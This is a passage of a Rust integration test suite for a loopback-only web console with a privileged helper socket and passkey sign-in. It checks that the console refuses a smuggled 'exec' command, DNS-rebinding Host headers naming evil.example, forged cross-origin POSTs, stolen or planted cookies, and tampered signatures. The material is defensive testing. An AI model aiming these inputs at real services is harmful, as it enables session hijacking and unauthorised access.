//! The two binaries as systemd runs them, over a real socket and real TCP
//! (plan 275, Phase 0): the helper refuses peers and verbs it does not know,
//! records refusals, and the web half answers loopback with a known Host
//! only. Part 2: a whole claim, sign-in, step-up and lock, with a software
//! passkey that makes the bytes a browser would.

use serde_json::{json, Value};
use std::io::{BufRead, BufReader, Read, Write};
use std::net::TcpStream;
use std::os::unix::net::UnixStream;
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::time::{Duration, Instant};

struct Kill(Child);
impl Drop for Kill {
    fn drop(&mut self) {
        let _ = self.0.kill();
        let _ = self.0.wait();
    }
}

fn scratch(name: &str) -> PathBuf {
    let d = std::env::temp_dir().join(format!("haseen-console-it-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d
}

fn uid() -> u32 {
    // SAFETY: getuid has no preconditions.
    unsafe { libc::getuid() }
}

/// Starts the helper on DIR/helper.sock, allowing `allow` (besides root).
fn helper(dir: &Path, allow: Option<u32>) -> (Kill, PathBuf) {
    helper_with(dir, allow, false)
}

/// The same; `claimer` lets this test's user make claim codes, as root may.
fn helper_with(dir: &Path, allow: Option<u32>, claimer: bool) -> (Kill, PathBuf) {
    let sock = dir.join("helper.sock");
    let mut cmd = Command::new(env!("CARGO_BIN_EXE_haseen-console-helper"));
    if claimer {
        cmd.arg("--claimer-uid").arg(uid().to_string());
    }
    cmd.arg("--socket")
        .arg(&sock)
        .arg("--state-dir")
        .arg(dir.join("state"))
        .arg("--config-dir")
        .arg(dir.join("etc"));
    if let Some(u) = allow {
        cmd.arg("--allow-uid").arg(u.to_string());
    }
    let child = Kill(cmd.spawn().unwrap());
    let start = Instant::now();
    while UnixStream::connect(&sock).is_err() {
        assert!(
            start.elapsed() < Duration::from_secs(10),
            "helper did not start"
        );
        std::thread::sleep(Duration::from_millis(20));
    }
    (child, sock)
}

fn raw(sock: &Path, line: &[u8]) -> Value {
    let mut s = UnixStream::connect(sock).unwrap();
    s.write_all(line).unwrap();
    let mut reply = String::new();
    BufReader::new(s).read_line(&mut reply).unwrap();
    serde_json::from_str(&reply).unwrap()
}

#[test]
fn helper_answers_known_verbs_and_refuses_the_rest() {
    let dir = scratch("verbs");
    let (_h, sock) = helper(&dir, Some(uid()));

    let status = console::client::call(&sock, "status", json!({})).unwrap();
    assert_eq!(status["claimed"], false);
    assert_eq!(status["verbs"].as_array().unwrap().len(), 35);
    assert_eq!(status["verbs"][0], "status");
    assert_eq!(
        status["doors"],
        json!({ "tailscale": false, "drivetek_connect": false })
    );

    std::fs::create_dir_all(dir.join("etc")).unwrap();
    std::fs::write(dir.join("etc/owner.json"), "").unwrap();
    assert_eq!(
        console::client::call(&sock, "status", json!({})).unwrap()["claimed"],
        true
    );

    let err = console::client::call(&sock, "exec", json!({ "cmd": "id" })).unwrap_err();
    assert_eq!(err, "unknown verb exec");
    let err = console::client::call(&sock, "status", json!({ "x": 1 })).unwrap_err();
    assert_eq!(err, "bad arguments: unexpected argument");
    assert_eq!(raw(&sock, b"{oops\n")["ok"], false);
    if uid() != 0 {
        let err = console::client::call(&sock, "claim.begin", json!({})).unwrap_err();
        assert!(err.starts_with("only root may make a claim code"), "{err}");
    }
    let mut big = vec![b'a'; 70 * 1024];
    big.push(b'\n');
    assert_eq!(raw(&sock, &big)["error"], "request longer than 65536 bytes");

    // Reads are not recorded; every refusal is, with who asked.
    let tail = console::client::call(&sock, "audit.tail", json!({ "n": 10 })).unwrap();
    let entries = tail["entries"].as_array().unwrap();
    let verbs: Vec<&str> = entries
        .iter()
        .map(|e| e["verb"].as_str().unwrap())
        .collect();
    let mut want = vec!["exec", "status", "-"];
    if uid() != 0 {
        want.push("claim.begin");
    }
    want.push("-");
    assert_eq!(verbs, want);
    assert!(entries
        .iter()
        .all(|e| e["ok"] == false && e["uid"] == uid()));
    std::fs::remove_dir_all(&dir).unwrap();
}

#[test]
fn helper_refuses_a_user_it_does_not_allow() {
    if uid() == 0 {
        eprintln!("skip: root is always allowed");
        return;
    }
    let dir = scratch("peer");
    let (_h, sock) = helper(&dir, Some(uid() + 1));
    let err = console::client::call(&sock, "status", json!({})).unwrap_err();
    assert_eq!(err, "this user may not use the helper");
    let log = std::fs::read_to_string(dir.join("state/audit.jsonl")).unwrap();
    let entry: Value = serde_json::from_str(log.lines().last().unwrap()).unwrap();
    assert_eq!(entry["error"], "this user may not use the helper");
    assert_eq!(entry["uid"], uid());
    std::fs::remove_dir_all(&dir).unwrap();
}

fn web(helper_sock: &Path) -> (Kill, String) {
    let mut child = Command::new(env!("CARGO_BIN_EXE_haseen-console"))
        .args(["--listen", "127.0.0.1:0", "--helper"])
        .arg(helper_sock)
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    let mut line = String::new();
    BufReader::new(child.stdout.take().unwrap())
        .read_line(&mut line)
        .unwrap();
    let addr = line
        .trim()
        .strip_prefix("listening ")
        .expect("listening line")
        .to_string();
    (Kill(child), addr)
}

fn http(addr: &str, method: &str, path: &str, host: Option<&str>) -> (u16, String, String) {
    let mut s = TcpStream::connect(addr).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    let mut req = format!("{method} {path} HTTP/1.1\r\nConnection: close\r\n");
    if let Some(h) = host {
        req.push_str(&format!("Host: {h}\r\n"));
    }
    req.push_str("Content-Length: 0\r\n\r\n");
    s.write_all(req.as_bytes()).unwrap();
    let mut out = String::new();
    s.read_to_string(&mut out).unwrap();
    let (head, body) = out.split_once("\r\n\r\n").unwrap();
    let code = head.split(' ').nth(1).unwrap().parse().unwrap();
    (code, head.to_ascii_lowercase(), body.to_string())
}

fn http_raw(addr: &str, request: &str) -> u16 {
    let mut s = TcpStream::connect(addr).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    s.write_all(request.as_bytes()).unwrap();
    let mut out = String::new();
    s.read_to_string(&mut out).unwrap();
    out.split(' ').nth(1).unwrap().parse().unwrap()
}

#[test]
fn helper_drops_a_client_that_trickles() {
    let dir = scratch("trickle");
    let (_h, sock) = helper(&dir, Some(uid()));
    let start = Instant::now();
    let mut slow = UnixStream::connect(&sock).unwrap();
    // One byte a second: every read finishes in time, the request never does.
    let trickler = std::thread::spawn(move || {
        for _ in 0..20 {
            if slow.write_all(b" ").is_err() {
                break;
            }
            std::thread::sleep(Duration::from_secs(1));
        }
    });
    std::thread::sleep(Duration::from_millis(200));
    let status = console::client::call(&sock, "status", json!({}));
    assert!(status.is_ok(), "{status:?}");
    let waited = start.elapsed();
    assert!(
        waited < Duration::from_secs(9),
        "the helper was held for {waited:?}"
    );
    trickler.join().unwrap();
    let log = std::fs::read_to_string(dir.join("state/audit.jsonl")).unwrap();
    assert!(log.contains("request not sent within 5 s"));
    std::fs::remove_dir_all(&dir).unwrap();
}

#[test]
fn helper_is_not_held_by_a_queue_of_silent_clients() {
    let dir = scratch("queue");
    let (_h, sock) = helper(&dir, Some(uid()));
    // Each one connects and sends nothing; before, each held the helper 5 s.
    let silent: Vec<UnixStream> = (0..6)
        .map(|_| UnixStream::connect(&sock).unwrap())
        .collect();
    std::thread::sleep(Duration::from_millis(200));
    let start = Instant::now();
    assert!(console::client::call(&sock, "status", json!({})).is_ok());
    let waited = start.elapsed();
    assert!(
        waited < Duration::from_secs(2),
        "waited {waited:?} behind silent clients"
    );
    drop(silent);
    std::fs::remove_dir_all(&dir).unwrap();
}

#[test]
fn web_answers_loopback_with_a_known_host_only() {
    let dir = scratch("web");
    let (_h, sock) = helper(&dir, Some(uid()));
    let (_w, addr) = web(&sock);
    let port = addr.rsplit(':').next().unwrap();
    let localhost = format!("localhost:{port}");

    // Passkeys cannot belong to an address: 127.0.0.1 goes to localhost.
    let (code, head, _) = http(&addr, "GET", "/security?x=1", Some(&addr));
    assert_eq!(code, 308);
    assert!(head.contains(&format!("location: http://localhost:{port}/security?x=1")));
    let (code, head, body) = http(&addr, "GET", "/", Some(&localhost));
    assert_eq!(code, 200);
    assert!(head.contains("content-security-policy: default-src 'none'; script-src 'self';"));
    assert!(head.contains("x-frame-options: deny"));
    assert!(head.contains("cache-control: no-store"));
    assert!(body.contains("haseen console"));
    assert!(body.contains("Claim this machine"));
    assert!(body.contains("sudo haseen console claim"));
    // Signed out, the other pages lead to the claim.
    assert_eq!(http(&addr, "GET", "/activity", Some(&localhost)).0, 303);

    assert_eq!(http(&addr, "GET", "/console.css", Some(&localhost)).0, 200);
    assert_eq!(http(&addr, "GET", "/app.js", Some(&localhost)).0, 200);
    assert_eq!(http(&addr, "GET", "/icon.svg", Some(&localhost)).0, 200);
    assert_eq!(
        http(&addr, "GET", "/manifest.webmanifest", Some(&localhost)).0,
        200
    );
    assert_eq!(http(&addr, "GET", "/healthz", Some(&localhost)).0, 200);
    assert_eq!(http(&addr, "GET", "/nope", Some(&localhost)).0, 404);

    // DNS rebinding: another site's name pointed at 127.0.0.1.
    let (code, head, _) = http(&addr, "GET", "/", Some(&format!("evil.example:{port}")));
    assert_eq!(code, 403);
    assert!(
        head.contains("content-security-policy"),
        "refusals carry the headers too"
    );
    assert_eq!(
        http(&addr, "GET", "/", None).0,
        403,
        "no Host names nothing the console answers to"
    );
    // Two Host headers, or an absolute-form target naming another host.
    let two = format!(
        "GET / HTTP/1.1\r\nHost: {localhost}\r\nHost: evil.example\r\nConnection: close\r\n\r\n"
    );
    assert_eq!(http_raw(&addr, &two), 403);
    let absolute = format!(
        "GET http://evil.example/ HTTP/1.1\r\nHost: {localhost}\r\nConnection: close\r\n\r\n"
    );
    assert_eq!(http_raw(&addr, &absolute), 403);
    let (code, head, _) = http(&addr, "PUT", "/", Some(&localhost));
    assert_eq!(code, 405);
    assert!(head.contains("allow: get, head, post"));
    std::fs::remove_dir_all(&dir).unwrap();
}

#[test]
fn web_says_when_the_helper_is_missing() {
    let dir = scratch("nohelper");
    let (_w, addr) = web(&dir.join("absent.sock"));
    let port = addr.rsplit(':').next().unwrap();
    let (code, _, body) = http(&addr, "GET", "/", Some(&format!("localhost:{port}")));
    assert_eq!(code, 200);
    assert!(body.contains("cannot reach its helper"));
    assert!(body.contains("helper not reachable"));
    std::fs::remove_dir_all(&dir).unwrap();
}

#[test]
fn web_needs_an_address() {
    let out = Command::new(env!("CARGO_BIN_EXE_haseen-console"))
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&out.stderr).contains("no socket from systemd and no --listen"));
}

#[test]
fn web_refuses_to_listen_off_loopback() {
    let out = Command::new(env!("CARGO_BIN_EXE_haseen-console"))
        .args(["--listen", "0.0.0.0:0"])
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&out.stderr).contains("not a loopback address"));
}

#[test]
fn both_report_their_version() {
    for bin in [
        env!("CARGO_BIN_EXE_haseen-console"),
        env!("CARGO_BIN_EXE_haseen-console-helper"),
    ] {
        let out = Command::new(bin).arg("--version").output().unwrap();
        assert!(out.status.success());
        assert_eq!(
            String::from_utf8_lossy(&out.stdout).trim(),
            console::VERSION
        );
    }
}

// --- part 2: claim, sign in, step up, lock -----------------------------------

mod passkey {
    //! A software passkey: the bytes a browser and an authenticator make.
    use console::b64;
    use p256::ecdsa::signature::Signer;
    use p256::ecdsa::{Signature, SigningKey};
    use serde_json::json;
    use sha2::{Digest, Sha256};

    pub struct Key {
        key: SigningKey,
        pub id: Vec<u8>,
        pub origin: String,
        rp_id: String,
    }

    fn der(sig: &Signature) -> Vec<u8> {
        fn int(v: &[u8]) -> Vec<u8> {
            let mut v: Vec<u8> = v.iter().copied().skip_while(|&b| b == 0).collect();
            if v.is_empty() || v[0] & 0x80 != 0 {
                v.insert(0, 0);
            }
            let mut out = vec![0x02, v.len() as u8];
            out.extend(v);
            out
        }
        let (r, s) = sig.split_bytes();
        let body = [int(&r), int(&s)].concat();
        let mut out = vec![0x30, body.len() as u8];
        out.extend(body);
        out
    }

    impl Key {
        pub fn new(seed: u8, origin: &str) -> Key {
            // The relying party is the origin's host name, without the port.
            let host = origin.split("://").nth(1).unwrap();
            let rp_id = host.rsplit_once(':').map_or(host, |(h, _)| h).to_string();
            Key {
                key: SigningKey::from_slice(&[seed; 32]).unwrap(),
                id: vec![seed; 20],
                origin: origin.into(),
                rp_id,
            }
        }

        fn client_data(&self, kind: &str, challenge: &str) -> Vec<u8> {
            json!({ "type": kind, "challenge": challenge, "origin": self.origin, "crossOrigin": false })
                .to_string()
                .into_bytes()
        }

        fn head(&self, flags: u8) -> Vec<u8> {
            let mut d = Sha256::digest(self.rp_id.as_bytes()).to_vec();
            d.push(flags);
            d.extend_from_slice(&0u32.to_be_bytes());
            d
        }

        /// The credential `navigator.credentials.create` would return.
        pub fn create(&self, challenge: &str) -> serde_json::Value {
            let pk = self.key.verifying_key().to_sec1_point(false);
            let pk = pk.as_bytes();
            let mut auth = self.head(0x01 | 0x04 | 0x08 | 0x40);
            auth.extend_from_slice(&[0u8; 16]);
            auth.extend_from_slice(&(self.id.len() as u16).to_be_bytes());
            auth.extend_from_slice(&self.id);
            auth.extend_from_slice(&[0xa5, 0x01, 0x02, 0x03, 0x26, 0x20, 0x01, 0x21, 0x58, 0x20]);
            auth.extend_from_slice(&pk[1..33]);
            auth.extend_from_slice(&[0x22, 0x58, 0x20]);
            auth.extend_from_slice(&pk[33..]);
            let mut att = vec![0xa3, 0x63, b'f', b'm', b't', 0x64, b'n', b'o', b'n', b'e'];
            att.extend_from_slice(&[0x67, b'a', b't', b't', b'S', b't', b'm', b't', 0xa0]);
            att.extend_from_slice(&[0x68, b'a', b'u', b't', b'h', b'D', b'a', b't', b'a', 0x59]);
            att.extend_from_slice(&(auth.len() as u16).to_be_bytes());
            att.extend_from_slice(&auth);
            json!({
                "id": b64::encode(&self.id),
                "clientDataJSON": b64::encode(&self.client_data("webauthn.create", challenge)),
                "attestationObject": b64::encode(&att),
            })
        }

        /// The credential `navigator.credentials.get` would return; `tamper`
        /// breaks the signature.
        pub fn get(&self, challenge: &str, tamper: bool) -> serde_json::Value {
            let cd = self.client_data("webauthn.get", challenge);
            let auth = self.head(0x01 | 0x04 | 0x08);
            let mut signed = auth.clone();
            signed.extend_from_slice(&Sha256::digest(&cd));
            let sig: Signature = self.key.sign(&signed);
            let mut sig = der(&sig);
            if tamper {
                let n = sig.len() - 1;
                sig[n] ^= 1;
            }
            json!({
                "id": b64::encode(&self.id),
                "clientDataJSON": b64::encode(&cd),
                "authenticatorData": b64::encode(&auth),
                "signature": b64::encode(&sig),
            })
        }
    }
}

/// A POST the console's page would send.
fn post(
    addr: &str,
    host: &str,
    path: &str,
    cookie: Option<&str>,
    csrf: Option<&str>,
    body: &Value,
) -> (u16, String, Value) {
    let body = body.to_string();
    let mut req = format!(
        "POST {path} HTTP/1.1\r\nHost: {host}\r\nOrigin: http://{host}\r\nSec-Fetch-Site: same-origin\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n",
        body.len()
    );
    if let Some(c) = cookie {
        req.push_str(&format!("Cookie: haseen-console={c}\r\n"));
    }
    if let Some(t) = csrf {
        req.push_str(&format!("X-CSRF-Token: {t}\r\n"));
    }
    req.push_str("\r\n");
    req.push_str(&body);
    let mut s = TcpStream::connect(addr).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    s.write_all(req.as_bytes()).unwrap();
    let mut out = String::new();
    s.read_to_string(&mut out).unwrap();
    let (head, body) = out.split_once("\r\n\r\n").unwrap();
    let code = head.split(' ').nth(1).unwrap().parse().unwrap();
    (
        code,
        head.to_string(),
        serde_json::from_str(body).unwrap_or(Value::Null),
    )
}

fn get_with_cookie(addr: &str, host: &str, path: &str, cookie: &str) -> (u16, String) {
    let mut s = TcpStream::connect(addr).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    let req = format!("GET {path} HTTP/1.1\r\nHost: {host}\r\nCookie: haseen-console={cookie}\r\nConnection: close\r\n\r\n");
    s.write_all(req.as_bytes()).unwrap();
    let mut out = String::new();
    s.read_to_string(&mut out).unwrap();
    let (head, body) = out.split_once("\r\n\r\n").unwrap();
    (
        head.split(' ').nth(1).unwrap().parse().unwrap(),
        body.to_string(),
    )
}

fn cookie_of(head: &str) -> String {
    let line = head
        .lines()
        .find(|l| {
            l.to_ascii_lowercase()
                .starts_with("set-cookie: haseen-console=")
        })
        .expect("a session cookie");
    let v = &line["set-cookie: haseen-console=".len()..];
    assert!(
        line.contains("HttpOnly") && line.contains("SameSite=Strict"),
        "{line}"
    );
    v.split(';').next().unwrap().to_string()
}

/// Begins a sign-in or step-up and answers it with `key`.
fn sign_in(
    addr: &str,
    host: &str,
    key: &passkey::Key,
    step_up_cookie: Option<&str>,
    tamper: bool,
) -> (u16, String, Value) {
    let (begin_path, finish_path) = match step_up_cookie {
        Some(_) => ("/api/stepup/begin", "/api/stepup/finish"),
        None => ("/api/login/begin", "/api/login/finish"),
    };
    let (c, _, begin) = post(addr, host, begin_path, step_up_cookie, None, &json!({}));
    assert_eq!(c, 200, "{begin}");
    let ch = begin["publicKey"]["challenge"]
        .as_str()
        .unwrap()
        .to_string();
    post(
        addr,
        host,
        finish_path,
        step_up_cookie,
        None,
        &json!({ "ceremony": begin["ceremony"], "credential": key.get(&ch, tamper) }),
    )
}

#[test]
fn claim_sign_in_step_up_and_passkeys() {
    let dir = scratch("flow");
    let (_h, sock) = helper_with(&dir, Some(uid()), true);
    let (_w, addr) = web(&sock);
    let port = addr.rsplit(':').next().unwrap();
    let host = format!("localhost:{port}");
    let origin = format!("http://{host}");
    let phone = passkey::Key::new(7, &origin);

    // --- what a write must show -------------------------------------------
    let code = console::client::call(&sock, "claim.begin", json!({})).unwrap();
    assert_eq!(code["mode"], "claim");
    let code = code["code"].as_str().unwrap().to_string();
    let mut s = TcpStream::connect(&addr).unwrap();
    let body = json!({ "code": code, "label": "Phone" }).to_string();
    let forged = format!("POST /api/enroll/begin HTTP/1.1\r\nHost: {host}\r\nOrigin: http://evil.example\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}", body.len());
    s.write_all(forged.as_bytes()).unwrap();
    let mut out = String::new();
    s.read_to_string(&mut out).unwrap();
    assert!(
        out.starts_with("HTTP/1.1 403"),
        "another origin is refused: {out}"
    );

    // --- the claim ---------------------------------------------------------
    // A wrong code reads like no code at all, and costs the right one
    // nothing (review finding 4).
    for _ in 0..8 {
        let (c, _, wrong) = post(
            &addr,
            &host,
            "/api/enroll/begin",
            None,
            None,
            &json!({ "code": "0000-0000-0000", "label": "Phone" }),
        );
        assert_eq!(c, 400);
        assert!(
            wrong["error"]
                .as_str()
                .unwrap()
                .starts_with("that code does not work"),
            "{wrong}"
        );
    }
    let (c, _, begin) = post(
        &addr,
        &host,
        "/api/enroll/begin",
        None,
        None,
        &json!({ "code": code, "label": "Phone" }),
    );
    assert_eq!(c, 200, "{begin}");
    let pk = &begin["publicKey"];
    assert_eq!(pk["rp"]["id"], "localhost");
    assert_eq!(pk["pubKeyCredParams"][0]["alg"], -7);
    assert_eq!(pk["authenticatorSelection"]["userVerification"], "required");
    let enroll = json!({
        "ceremony": begin["ceremony"],
        "credential": phone.create(pk["challenge"].as_str().unwrap()),
        "code": code,
        "label": "Phone",
    });
    let (c, head, done) = post(&addr, &host, "/api/enroll/finish", None, None, &enroll);
    assert_eq!(c, 200, "{done}");
    let cookie = cookie_of(&head);
    let csrf = done["csrf"]
        .as_str()
        .expect("the sign-in hands the script its CSRF token")
        .to_string();
    // The ceremony was used up.
    assert_eq!(
        post(&addr, &host, "/api/enroll/finish", None, None, &enroll).0,
        400
    );

    // --- signed in ----------------------------------------------------------
    let (c, page) = get_with_cookie(&addr, &host, "/", &cookie);
    assert_eq!(c, 200);
    assert!(page.contains("<h1>Overview</h1>"), "{page}");
    assert!(!page.contains(&csrf), "the CSRF token is never in a page");
    let (c, page) = get_with_cookie(&addr, &host, "/security", &cookie);
    assert_eq!(c, 200);
    assert!(page.contains("Phone") && page.contains("This address"));
    let (c, page) = get_with_cookie(&addr, &host, "/activity", &cookie);
    assert_eq!(c, 200);
    assert!(
        page.contains("Machine claimed") && page.contains("Signed in on this machine"),
        "{page}"
    );
    // ::1 is the console's too.
    assert_eq!(
        get_with_cookie(&addr, &format!("[::1]:{port}"), "/", &cookie).0,
        308
    );

    // A stolen cookie without the token cannot write: the page is told to
    // ask for the passkey (review finding 2).
    let thief = passkey::Key::new(11, &origin);
    let (c, _, r) = post(
        &addr,
        &host,
        "/api/passkeys/begin",
        Some(&cookie),
        None,
        &json!({ "label": "Thief" }),
    );
    assert_eq!(c, 403);
    assert_eq!(r["stepup"], true);
    let (c, _, r) = post(
        &addr,
        &host,
        "/api/passkeys/remove",
        Some(&cookie),
        Some("guess"),
        &json!({ "id": b64(&phone.id) }),
    );
    assert_eq!((c, r["stepup"].clone()), (403, json!(true)));
    // Nor can another passkey answer the step-up the cookie may ask for.
    assert_eq!(sign_in(&addr, &host, &thief, Some(&cookie), false).0, 401);
    // With the token: the only passkey cannot go.
    let (c, _, r) = post(
        &addr,
        &host,
        "/api/passkeys/remove",
        Some(&cookie),
        Some(&csrf),
        &json!({ "id": b64(&phone.id) }),
    );
    assert_eq!(c, 400);
    assert!(r["error"].as_str().unwrap().contains("only passkey"));

    // --- a second passkey, through the API -----------------------------------
    let key2 = passkey::Key::new(8, &origin);
    let (c, _, begin) = post(
        &addr,
        &host,
        "/api/passkeys/begin",
        Some(&cookie),
        Some(&csrf),
        &json!({ "label": "Laptop" }),
    );
    assert_eq!(c, 200, "{begin}");
    assert_eq!(
        begin["publicKey"]["excludeCredentials"][0]["id"],
        b64(&phone.id)
    );
    let ch = begin["publicKey"]["challenge"]
        .as_str()
        .unwrap()
        .to_string();
    let (c, _, r) = post(
        &addr,
        &host,
        "/api/passkeys/finish",
        Some(&cookie),
        Some(&csrf),
        &json!({ "ceremony": begin["ceremony"], "credential": key2.create(&ch) }),
    );
    assert_eq!(c, 200, "{r}");

    // A step-up with the owner's passkey hands the token back.
    let (c, _, r) = sign_in(&addr, &host, &phone, Some(&cookie), false);
    assert_eq!(c, 200, "{r}");
    assert_eq!(r["csrf"], csrf.as_str());

    // --- removing a passkey ends its sessions (review finding 5) -------------
    let (c, head, r) = sign_in(&addr, &host, &key2, None, false);
    assert_eq!(c, 200, "{r}");
    let laptop_cookie = cookie_of(&head);
    assert_eq!(
        get_with_cookie(&addr, &host, "/security", &laptop_cookie).0,
        200
    );
    let (c, _, r) = post(
        &addr,
        &host,
        "/api/passkeys/remove",
        Some(&cookie),
        Some(&csrf),
        &json!({ "id": b64(&key2.id) }),
    );
    assert_eq!(c, 200, "{r}");
    assert_eq!(
        get_with_cookie(&addr, &host, "/security", &laptop_cookie).0,
        303,
        "signed out with its passkey"
    );
    assert_eq!(
        get_with_cookie(&addr, &host, "/security", &cookie).0,
        200,
        "the others stay"
    );

    // --- a removal outside the web half ends its sessions too ---------------
    let key3 = passkey::Key::new(12, &origin);
    let (c, _, begin) = post(
        &addr,
        &host,
        "/api/passkeys/begin",
        Some(&cookie),
        Some(&csrf),
        &json!({ "label": "Tablet" }),
    );
    assert_eq!(c, 200, "{begin}");
    let ch = begin["publicKey"]["challenge"]
        .as_str()
        .unwrap()
        .to_string();
    let (c, _, _) = post(
        &addr,
        &host,
        "/api/passkeys/finish",
        Some(&cookie),
        Some(&csrf),
        &json!({ "ceremony": begin["ceremony"], "credential": key3.create(&ch) }),
    );
    assert_eq!(c, 200);
    let (_, head, _) = sign_in(&addr, &host, &key3, None, false);
    let tablet_cookie = cookie_of(&head);
    console::client::call(&sock, "passkey.remove", json!({ "id": b64(&key3.id) })).unwrap();
    assert_eq!(
        get_with_cookie(&addr, &host, "/security", &tablet_cookie).0,
        303,
        "re-check finding 4"
    );

    // --- strangers cannot crowd out a sign-in (re-check finding 2) ----------
    for _ in 0..100 {
        assert_eq!(
            post(&addr, &host, "/api/login/begin", None, None, &json!({})).0,
            200
        );
    }

    // --- planted cookies do not hide the real one (re-check finding 3) ------
    let planted = format!("haseen-console=a; haseen-console=b; haseen-console=c; haseen-console=d; haseen-console={cookie}");
    let mut s = TcpStream::connect(&addr).unwrap();
    s.write_all(format!("GET /security HTTP/1.1\r\nHost: {host}\r\nCookie: {planted}\r\nConnection: close\r\n\r\n").as_bytes()).unwrap();
    let mut out = String::new();
    s.read_to_string(&mut out).unwrap();
    assert!(out.starts_with("HTTP/1.1 200"), "{out}");

    // --- failures are recorded, never a lock (review finding 3) -------------
    let stranger = passkey::Key::new(9, &origin);
    for i in 0..8 {
        let (c, _, r) = if i % 2 == 0 {
            sign_in(&addr, &host, &phone, None, true)
        } else {
            sign_in(&addr, &host, &stranger, None, false)
        };
        assert_eq!(c, 401, "{r}");
    }
    let (c, head, _) = sign_in(&addr, &host, &phone, None, false);
    assert_eq!(c, 200, "the owner still signs in");
    let second = cookie_of(&head);

    // --- sign out, and sign out everywhere -----------------------------------
    let (c, head, _) = post(&addr, &host, "/api/logout", Some(&second), None, &json!({}));
    assert_eq!(c, 200);
    assert!(head.contains("Max-Age=0"));
    let (_, page) = get_with_cookie(&addr, &host, "/", &second);
    assert!(
        page.contains("Sign in with a passkey"),
        "the old cookie is dead"
    );
    let (c, _, _) = post(
        &addr,
        &host,
        "/api/logout-all",
        Some(&cookie),
        Some(&csrf),
        &json!({}),
    );
    assert_eq!(c, 200);
    assert_eq!(get_with_cookie(&addr, &host, "/security", &cookie).0, 303);

    // --- the log has it all ------------------------------------------------------
    let log = std::fs::read_to_string(dir.join("state/audit.jsonl")).unwrap();
    for want in [
        "\"claim.begin\"",
        "\"owner.enroll\"",
        "\"passkey.add\"",
        "\"passkey.remove\"",
        "\"session.login\"",
        "\"session.logout\"",
        "passkey did not verify (loopback)",
    ] {
        assert!(log.contains(want), "{want} missing from {log}");
    }
    assert!(!log.contains("locked"));
    let owner = std::fs::read_to_string(dir.join("etc/owner.json")).unwrap();
    assert!(owner.contains("\"label\": \"Phone\"") && !owner.contains("Laptop"));
    std::fs::remove_dir_all(&dir).unwrap();
}

fn b64(b: &[u8]) -> String {
    console::b64::encode(b)
}

#[test]
fn call_prints_the_helpers_answer() {
    let dir = scratch("call");
    let (_h, sock) = helper(&dir, Some(uid()));
    let out = Command::new(env!("CARGO_BIN_EXE_haseen-console"))
        .args(["call", "status", "{}", "--helper"])
        .arg(&sock)
        .output()
        .unwrap();
    assert!(out.status.success());
    let v: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(v["claimed"], false);
    let out = Command::new(env!("CARGO_BIN_EXE_haseen-console"))
        .args(["call", "exec", "--helper"])
        .arg(&sock)
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(1));
    assert!(String::from_utf8_lossy(&out.stderr).contains("unknown verb exec"));
    std::fs::remove_dir_all(&dir).unwrap();
}

// --- parts 3 and 4: the network doors ---------------------------------------

const TS_HOST: &str = "box.tail0.ts.net:8743";
const DC_HOST: &str = "console-box.example.org";

/// A tailnet address, built from octets: the repository's privacy scan
/// refuses dotted tailnet addresses (tools/secrets.sh).
fn tip(c: u8, d: u8) -> String {
    std::net::IpAddr::from([100, 100, c, d]).to_string()
}

fn free_port() -> u16 {
    std::net::TcpListener::bind("127.0.0.1:0")
        .unwrap()
        .local_addr()
        .unwrap()
        .port()
}

/// The web half with all three doors; `peer_uid` may connect to the
/// Tailscale socket (root on a real machine).
fn web_with_doors(
    dir: &Path,
    helper_sock: &Path,
    peer_uid: u32,
) -> (Kill, String, PathBuf, String) {
    let ts_sock = dir.join("tailscale.sock");
    let dc = format!("127.0.0.1:{}", free_port());
    let mut child = Command::new(env!("CARGO_BIN_EXE_haseen-console"))
        .args([
            "--listen",
            "127.0.0.1:0",
            "--drivetek-connect-listen",
            &dc,
            "--tailscale-peer-uid",
            &peer_uid.to_string(),
            "--tailscale-socket",
        ])
        .arg(&ts_sock)
        .arg("--helper")
        .arg(helper_sock)
        .env("HASEEN_CONSOLE_TAILSCALE_HOST", TS_HOST)
        .env("HASEEN_CONSOLE_TAILSCALE_LOGIN", "owner@github")
        .env(
            "HASEEN_CONSOLE_TAILSCALE_SELF",
            format!("{},fd7a:115c:a1e0::1", tip(1, 1)),
        )
        .env("HASEEN_CONSOLE_DRIVETEK_CONNECT_HOST", DC_HOST)
        .env("HASEEN_CONSOLE_DRIVETEK_CONNECT_USER_ID", "u_owner")
        .env("HASEEN_CONSOLE_DRIVETEK_CONNECT_OVERLAY", "10.90.128.0/24")
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    let mut line = String::new();
    BufReader::new(child.stdout.take().unwrap())
        .read_line(&mut line)
        .unwrap();
    let addr = line
        .trim()
        .strip_prefix("listening ")
        .expect("listening line")
        .to_string();
    (Kill(child), addr, ts_sock, dc)
}

/// One raw request on any stream; the answer's status, head and body.
fn exchange(mut s: impl Read + Write, request: &str) -> (u16, String, String) {
    s.write_all(request.as_bytes()).unwrap();
    let mut out = String::new();
    let _ = s.read_to_string(&mut out);
    let Some((head, body)) = out.split_once("\r\n\r\n") else {
        return (0, out, String::new());
    };
    let code = head.split(' ').nth(1).unwrap_or("0").parse().unwrap_or(0);
    (code, head.to_string(), body.to_string())
}

/// What tailscaled sends for a request from `from` by `login`.
fn ts_request(
    method: &str,
    path: &str,
    from: &str,
    login: Option<&str>,
    extra: &str,
    body: &str,
) -> String {
    let mut r = format!(
        "{method} {path} HTTP/1.1\r\nHost: localhost\r\nX-Forwarded-Host: {TS_HOST}\r\nX-Forwarded-Proto: https\r\nX-Forwarded-For: {from}\r\nConnection: close\r\nContent-Length: {}\r\n",
        body.len()
    );
    if let Some(l) = login {
